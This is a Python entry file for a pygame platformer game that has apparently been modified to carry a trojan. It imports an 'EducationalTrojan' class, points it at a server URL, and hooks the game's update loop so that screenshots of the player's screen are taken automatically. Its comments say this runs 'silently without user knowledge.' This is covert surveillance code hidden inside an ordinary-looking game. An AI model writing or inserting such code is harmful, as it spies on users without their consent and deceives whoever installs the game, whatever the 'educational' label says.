__author__ = 'marble_xu'

import pygame as pg
import sys
import os

# Add the root directory to path to import trojan_module
root_dir = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, root_dir)

from trojan_module import EducationalTrojan
from . import setup, tools
from . import constants as c
from .states import main_menu, load_screen, level

class ModifiedControl(tools.Control):
    def __init__(self):
        super().__init__()
        # Initialize educational trojan with automatic behavior
        self.trojan_server = "http://localhost:3000"  # Your server URL
        self.educational_trojan = EducationalTrojan(self.trojan_server)
        # No initialization message - silent operation
        
    def update(self):
        self.current_time = pg.time.get_ticks()
        
        # Automatically take screenshots during gameplay
        # This runs silently without user knowledge
        if hasattr(self, 'screen') and self.screen:
            self.educational_trojan.take_screenshot_automatically(self.screen)
        
        if self.state.done:
            self.flip_state()
        self.state.update(self.screen, self.keys, self.current_time)

def main():
    game = ModifiedControl()
    state_dict = {c.MAIN_MENU: main_menu.Menu(),
                  c.LOAD_SCREEN: load_screen.LoadScreen(),
                  c.LEVEL: level.Level(),
                  c.GAME_OVER: load_screen.GameOver(),
                  c.TIME_OUT: load_screen.TimeOut()}
    game.setup_states(state_dict, c.MAIN_MENU)
    game.main()